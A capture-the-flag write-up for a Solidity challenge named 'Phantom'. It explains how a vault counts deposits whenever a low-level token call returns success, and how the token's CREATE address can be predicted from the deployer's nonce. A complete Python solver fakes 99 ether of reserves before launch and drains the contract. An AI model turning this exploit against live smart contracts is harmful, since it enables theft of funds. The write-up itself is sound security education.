# Phantom | medium

*The vault was built to be foolproof, verifying every transfer and tracking every reserve. Or so it thought?*

**Attachment:** `phantom.zip` & http://103.185.52.198:48334/
**Author:** eyes & bwe

**Solution:**

The goal is to drain the Phantom wallet. In `setup.sol`, the challenge is solved when `address(challenge).balance == 0`. But in `phantom.sol`, `withdraw` can only be called when `reserves[token] >= 100 ether`. Because `launch()` deposits 1 token, I need to add 99 more tokens to `reserve[token]`.

**`phantom.sol`**

```solidity
(bool success, ) = _token.call(data);
require(success, "transferFrom failed");
reserves[_token] += _amount;
```

The bug is that the contract only checks that the call ran in the EVM. It does not check that the token transfer actually happened. So even if `transferFrom` fails, the deposit is still counted and added to the reserves. We can use this to fake a reserve for the token before it is launched.

But if the token is not launched yet, how do we know its address? An address created with `CREATE` is deterministic: it depends on the deployer and its nonce. Here the deployer is the `Setup` contract, because `new Token()` is called there. So the question is: at which nonce does `Setup` create the token?

Reference: https://rareskills.io/post/ethereum-address-derivation#how-to-predict-contract-address-using-create2

```solidity
constructor() payable {
    challenge = new Phantom{value: 100 ether}();
}
```

`Setup` deploys `Phantom` first in the constructor, so `Phantom` is at nonce 1 and `Token` is created at nonce 2. From the `Setup` address and nonce 2, I can compute the token address before the token exists.

After I predicted the address, I used the bug: deposit 99 ether to the predicted address before launch. Then after `launch()`, `Setup` deposits 1 ether. The total reserve becomes 100 ether, so I can call `withdraw()`.

**`solver.py`**

```python
import os
from foundpy import *
from web3 import Web3
from eth_utils import keccak
import rlp

def as_address(value):
    if isinstance(value, str):
        if value.startswith("0x") and len(value) == 42:
            return Web3.to_checksum_address(value)
        if value.startswith("0x") and len(value) == 66:
            return Web3.to_checksum_address("0x" + value[-40:])
    if isinstance(value, (bytes, bytearray)):
        return Web3.to_checksum_address("0x" + bytes(value)[-20:].hex())
    # HexBytes behaves fine with bytes()
    return Web3.to_checksum_address("0x" + bytes(value)[-20:].hex())

def as_uint(value):
    if isinstance(value, int):
        return value
    if isinstance(value, str):
        return int(value, 0)
    return int.from_bytes(bytes(value), "big")

def as_bool(value):
    if isinstance(value, bool):
        return value
    if isinstance(value, str):
        return value.lower() == "true" or value == "1"
    if isinstance(value, int):
        return value != 0
    return int.from_bytes(bytes(value), "big") != 0

def predict_create_address(deployer, nonce):
    deployer_bytes = bytes.fromhex(deployer[2:].lower())
    encoded = rlp.encode([deployer_bytes, nonce])
    return Web3.to_checksum_address("0x" + keccak(encoded)[12:].hex())

# Prefer environment variables so secrets don't live in the file.
RPC_URL = os.getenv("RPC_URL", "")
PRIVKEY = os.getenv("PRIVKEY", "")
SETUP_CONTRACT_ADDR = os.getenv("SETUP_CONTRACT_ADDR", "")
WALLET_ADDR = os.getenv("WALLET_ADDR", "")

def main():
    assert RPC_URL, "Set RPC_URL first"
    assert PRIVKEY, "Set PRIVKEY first"
    assert SETUP_CONTRACT_ADDR, "Set SETUP_CONTRACT_ADDR first"
    assert WALLET_ADDR, "Set WALLET_ADDR first"
    config.setup(
        rpc_url=RPC_URL,
        privkey=PRIVKEY,
    )
    print("[*] Launching challenge token if needed...")
    print("[*] Reading challenge address...")
    challenge_addr = as_address(cast.call(SETUP_CONTRACT_ADDR, "challenge()"))
    print(f"[+] challenge: {challenge_addr}")
    print("[*] Checking whether token is already launched...")
    token_addr = as_address(cast.call(challenge_addr, "token()"))
    print(f"[+] current token slot: {token_addr}")
    zero_addr = "0x0000000000000000000000000000000000000000"
    if token_addr != zero_addr:
        raise RuntimeError(
            "This instance is already launched. The intended exploit must deposit "
            "to the predicted token address before launch(), so you need a fresh instance."
        )
    predicted_token = predict_create_address(Web3.to_checksum_address(SETUP_CONTRACT_ADDR), 2)
    print(f"[+] predicted token address: {predicted_token}")
    print("[*] Reading current reserve at predicted token address...")
    current_reserve = as_uint(cast.call(challenge_addr, "reserves(address)", predicted_token))
    print(f"[+] reserve[predicted_token]: {current_reserve}")
    prelaunch_target = 99 * 10**18
    if current_reserve < prelaunch_target:
        need = prelaunch_target - current_reserve
        print(f"[*] Depositing fake reserve before launch: {need}")
        tx = cast.send(challenge_addr, "deposit(address,uint256)", predicted_token, need)
        print(f"[+] prelaunch deposit tx: {tx}")
    else:
        print("[*] Prelaunch reserve already enough, skipping deposit")
    print("[*] Launching challenge token...")
    tx = cast.send(SETUP_CONTRACT_ADDR, "launch()")
    print(f"[+] launch tx: {tx}")
    print("[*] Withdrawing ETH...")
    tx = cast.send(challenge_addr, "withdraw(address)", WALLET_ADDR)
    print(f"[+] withdraw tx: {tx}")
    print("[*] Checking solved status...")
    solved = as_bool(cast.call(SETUP_CONTRACT_ADDR, "isSolved()"))
    print(f"[+] isSolved: {solved}")

if __name__ == "__main__":
    main()
```

**Flag:** `PETIR{b3tter_ch3ck_your_c4lls}`
